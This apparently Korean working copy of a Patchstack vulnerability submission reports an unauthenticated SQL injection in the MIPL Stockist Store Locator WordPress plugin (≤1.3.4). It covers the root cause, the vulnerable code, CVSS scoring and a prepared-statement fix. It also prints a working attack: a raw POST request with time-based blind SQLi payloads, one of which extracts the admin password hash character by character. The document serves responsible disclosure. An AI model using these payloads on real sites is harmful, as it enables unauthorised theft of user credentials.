# Patchstack 제출 — 필드별 정리 (한글 검토용)

> ⚠️ **실제 제출은 영어로 하세요.** Patchstack 리뷰어는 국제팀이라 한글 리포트는 거부/보류될 수 있습니다.
> 이 문서는 **내용을 한글로 이해·검토**하기 위한 것이고, 폼에 붙여넣을 **영어 원문은
> `patchstack_submission_mipl_sqli.md`** 를 사용하세요. 아래 코드블록 값은 그대로 붙여넣어도 되도록 영어로 뒀습니다.

---

## ✅ 제출 전 스코프 확인 (먼저 읽기)

이 건은 지난 LA-Studio SSRF와 달리 **표준 바운티 프로그램 범위 안**입니다:

- **취약점 유형 = SQL Injection** — 인정 클래스.
- **Pre-requisite = Unauthenticated** — 인정 대상 (표준 프로그램은 Unauthenticated / Subscriber / Customer 접수).
  재현에 필요한 nonce는 익명 방문자가 스토어 로케이터 페이지에서 그냥 읽어가는 **공개 CSRF 토큰**이지
  인증 요건이 아니므로, 올바른 pre-requisite는 Unauthenticated 입니다.
- 그래도 **공개 PoC는 벤더 패치 또는 약 90일 유예 전까지 비공개** 유지하세요.

폼은 필드별 개별 입력입니다. 아래 값을 해당 필드에 그대로 넣으세요.

---

## 제출자 정보 (Submitter info)

**제출자 이름/별칭 (Submitter name or alias)**
```
[본인 이름 또는 핸들 직접 입력]
```

**연락 이메일 (Contact e-mail)**
```
[본인 이메일 직접 입력]
```

**웹사이트 (Website, 선택)**
```
(비워두거나 본인 사이트)
```

## 대상 정보 (Submission info)

**컴포넌트 유형 (Component type)** (드롭다운)
```
WordPress plugin
```

**대상 컴포넌트 (Affected component)**
```
MIPL Stockist Store Locator
```

**컴포넌트 슬러그 (Component slug)**
```
mipl-stockist-store-locator
```

**컴포넌트 링크 (Component link)**
```
https://wordpress.org/plugins/mipl-stockist-store-locator/
```

**버전 접두사 (Prefix)** (드롭다운)
```
≤ (Less than or equal)  — "이하"
```

**영향받는 버전 (Affected version)**
```
1.3.4
```

## 취약점 정보 (Vulnerability info)

**전제 권한 (Pre-requisite)** (드롭다운 — 필요한 최소 권한)
```
Unauthenticated   — 비인증 (범위 안 ✅)
```

**OWASP 2021 클래스 (Vulnerability class)** (드롭다운)
```
A03:2021 – Injection
```

**OWASP 2021 유형 (Vulnerability type)** (드롭다운 — A03 아래에서 SQL Injection 선택)
```
SQL Injection (SQLi)
```

**취약점 제목 (Title, 폼에서 요구 시)**
```
MIPL Stockist Store Locator <= 1.3.4 - Unauthenticated SQL Injection via store distance search
```
> (한글 뜻: MIPL Stockist Store Locator 1.3.4 이하 — 스토어 거리 검색을 통한 비인증 SQL 인젝션)

**취약점 설명 (Description, 1~2문장)** — 폼엔 아래 영어를 붙여넣기
```
MIPL Stockist Store Locator (<= 1.3.4) passes the store-search distance and coordinate
parameters through sanitize_text_field(wp_unslash()) — which strips WordPress's magic-quotes
without escaping SQL — and concatenates them directly into a $wpdb->get_col() query, allowing an
unauthenticated attacker to perform blind SQL injection and read arbitrary database data
(e.g. user password hashes).
```
> **한글 요약:** 이 플러그인(1.3.4 이하)은 스토어 검색의 거리·좌표 값을
> `sanitize_text_field(wp_unslash())`로 처리하는데, 이는 워드프레스 magic-quotes 슬래시를 제거만 할 뿐
> SQL을 이스케이프하지 않는다. 그 값을 `$wpdb->get_col()` 쿼리에 그대로 문자열 결합하므로,
> **비인증 공격자가 블라인드 SQL 인젝션으로 DB의 임의 데이터(예: 사용자 비밀번호 해시)를 읽을 수 있다.**

**재현 방법 (How to reproduce)** — 폼엔 아래 영어를 붙여넣기
```
Preconditions (typical for a deployed store locator): the [mipl_stockist_store_locator]
shortcode is placed on a public page, and at least one store exists (so the search query
returns a row for the injected HAVING/SELECT expression to evaluate).

1. Unauthenticated, GET a page containing the store-locator shortcode and copy the
   `mipl_sl_filter_nonce` value from the search form. WordPress nonces for logged-out visitors
   are identical for everyone, so this is a public CSRF token, not an authentication step.

2. Send the following unauthenticated POST to any front-end URL (a time-based blind payload):

       POST / HTTP/1.1
       Host: <target>
       Content-Type: application/x-www-form-urlencoded

       mipl_action=miplsl_load_store&mipl_sl_filter_nonce=<NONCE>
       &mipl_sl_current_location_latitude=40.0&mipl_sl_current_location_longitude=10.0
       &mipl_sl_distance=999999' AND SLEEP(5)-- -

   The response is delayed ~5 seconds, versus an immediate response for a benign
   `mipl_sl_distance=50`, confirming SQL execution.

3. Escalate to data extraction with a conditional time-based payload, e.g. bit-by-bit:

       mipl_sl_distance=999999' AND IF(ASCII(SUBSTRING((SELECT user_pass FROM wp_users WHERE ID=1),1,1))>78, SLEEP(5), 0)-- -

Lab verification (local Docker, plugin 1.3.4): the benign request returned in 0.09s and the
`SLEEP(5)` payload in ~5s. A binary-search extraction script recovered, fully unauthenticated:
@@version = 8.0.46, CURRENT_USER() = wordpress@%, the administrator user_login = "admin", and
the administrator user_pass hash ($wp$2y$10$/Ym5uUQiUV0xuo...). Verified against the actual plugin.
```
> **한글 요약(재현 절차):**
> - **전제조건(배포된 로케이터라면 정상):** 공개 페이지에 `[mipl_stockist_store_locator]` 쇼트코드가 있고,
>   스토어가 1건 이상 존재(주입된 HAVING/SELECT 식이 평가될 행이 있어야 함).
> - **1단계:** 비인증 GET으로 쇼트코드 페이지를 열어 검색 폼의 `mipl_sl_filter_nonce`를 복사.
>   로그아웃 사용자용 워드프레스 nonce는 모두 동일 → 인증이 아니라 공개 CSRF 토큰.
> - **2단계:** 아무 프론트 URL에 비인증 POST. `mipl_sl_distance=999999' AND SLEEP(5)-- -` →
>   정상값(50)은 즉시, 이 페이로드는 ~5초 지연 → SQL 실행 확인.
> - **3단계:** `IF(ASCII(SUBSTRING(...))>N, SLEEP(5), 0)` 조건부 페이로드로 문자별 데이터 추출.
> - **랩 검증:** 정상 0.09초 vs SLEEP(5) ~5초. 이진탐색 스크립트로 비인증 상태에서
>   버전 8.0.46, DB 사용자 wordpress@%, 관리자 로그인 `admin`, 관리자 비밀번호 해시 `$wp$2y$10$/Ym5uUQiUV0xuo...` 복원.

## 추가 정보 (Additional)

**추가 정보 (Additional information, 선택 — 근본원인·권한경계·CVSS·패치)** — 폼엔 아래 영어를 붙여넣기
```
Vulnerable file: include/class-mipl-stockist-stores.php  (method mipl_get_stores_html)

Registration (mipl-stockist-store-locator.php:160): the handler is added to `init` when the
request carries POST mipl_action=miplsl_load_store, so it runs on any front-end URL for
unauthenticated visitors.

Guard (class-mipl-stockist-stores.php:310): only a nonce check
  wp_verify_nonce($_POST['mipl_sl_filter_nonce'], 'mipl_sl_filter_action')
There is NO capability / is_user_logged_in check. For logged-out users the nonce is emitted in
the public [mipl_stockist_store_locator] search form and is identical for all anonymous users,
so it does not constitute an authentication boundary.

Tainted inputs (class-mipl-stockist-stores.php:318-320):
  $distance  = sanitize_text_field(wp_unslash($_POST['mipl_sl_distance']));
  $latitude  = sanitize_text_field(wp_unslash($_POST['mipl_sl_current_location_latitude']));
  $longitude = sanitize_text_field(wp_unslash($_POST['mipl_sl_current_location_longitude']));

Sink (class-mipl-stockist-stores.php:352-355) — unescaped concatenation into a quoted query:
  $query = "SELECT post_id, ( $unit * acos ( cos ( radians('$latitude') ) * cos( radians(`latitude`) )
          * cos( radians(`longitude`) - radians('$longitude') ) + sin ( radians('$latitude') )
          * sin( radians(`latitude`) ) ) ) AS `distance`
          FROM `$sl_table_name` HAVING distance < '$distance' ORDER BY `distance`";
  $nearest_store_ids = $wpdb->get_col($query);

Root cause: wp_unslash() removes the WordPress magic-quotes layer and sanitize_text_field() does
NOT escape SQL, so the raw single quote reaches the quoted SQL string and breaks out. All three
parameters are injectable; mipl_sl_distance gives the cleanest HAVING breakout. ($unit is a fixed
float from the km/mile option and is not attacker-controlled.)

CWE: CWE-89 (SQL Injection)
CVSS 3.1: 7.5 (High) — CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N

Suggested remediation: use prepared statements / numeric casts (these values are numeric):
  $latitude  = (float) $_POST['mipl_sl_current_location_latitude'];
  $longitude = (float) $_POST['mipl_sl_current_location_longitude'];
  $distance  = (float) $_POST['mipl_sl_distance'];
  $query = $wpdb->prepare(
    "SELECT post_id, ( %f * acos( cos( radians(%f) ) * cos( radians(`latitude`) )
       * cos( radians(`longitude`) - radians(%f) ) + sin( radians(%f) ) * sin( radians(`latitude`) ) ) )
       AS distance FROM `{$sl_table_name}` HAVING distance < %f ORDER BY distance",
    $unit, $latitude, $longitude, $latitude, $distance);
  $nearest_store_ids = $wpdb->get_col($query);
Do not use sanitize_text_field for SQL context. Consider a capability check if the endpoint is
not intended for anonymous use.

References:
- https://cwe.mitre.org/data/definitions/89.html
- https://developer.wordpress.org/reference/classes/wpdb/prepare/
```
> **한글 요약(추가 정보):**
> - **취약 파일:** `include/class-mipl-stockist-stores.php`의 `mipl_get_stores_html()`.
> - **등록:** `mipl-stockist-store-locator.php:160` — POST `mipl_action=miplsl_load_store`이면
>   `init` 훅에 등록 → 모든 프론트 URL에서 비인증 실행.
> - **가드:** `:310` nonce 검사 하나뿐, capability/is_user_logged_in 검사 **없음**.
>   nonce는 공개 검색 폼에 노출되고 익명 사용자 전원 동일 → 인증 경계 아님.
> - **오염 입력(:318-320):** 거리·위도·경도를 `sanitize_text_field(wp_unslash($_POST))`로 받음.
> - **싱크(:352-355):** 따옴표 문맥에 이스케이프 없이 결합 후 `$wpdb->get_col()` 실행.
> - **근본 원인:** `wp_unslash`가 magic-quotes 방어를 벗겨내고 `sanitize_text_field`는 SQL을
>   이스케이프하지 않아 생 따옴표가 그대로 SQL로 들어감. 세 파라미터 모두 주입 가능(거리가 가장 깔끔).
> - **CWE-89 / CVSS 7.5 High.**
> - **패치:** 값이 숫자이므로 `(float)` 캐스팅 + `$wpdb->prepare()`(`%f`) 사용. SQL 문맥에
>   `sanitize_text_field` 의존 금지. 공개용이 아니면 capability 검사 추가 고려.

**파일 업로드 (Upload or drop files, 선택)**
```
(선택) 추출 PoC(poc/mipl_sqli_poc.py)나 짧은 영상 첨부. 무료 플러그인이라 프리미엄 아카이브 불필요.
```

---

## 제출 전 체크리스트
- [ ] 제출자 이름/이메일 입력
- [ ] 영향 버전 접두사(≤ 1.3.4)가 제출 시점 최신 릴리스와 맞는지 확인
- [ ] 공개 PoC는 벤더 패치 또는 약 90일 유예 전까지 비공개 유지
- [ ] 필요 시 WPScan(security@wpscan.com) 및/또는 MITRE CVE도 병행 제출
- [ ] 내부 상세 리포트: `reports/mipl-stockist-store-locator_1.3.4_SQLi.md`
- [ ] 실제 폼 붙여넣기용 영어 원문: `reports/patchstack_submission_mipl_sqli.md`
```
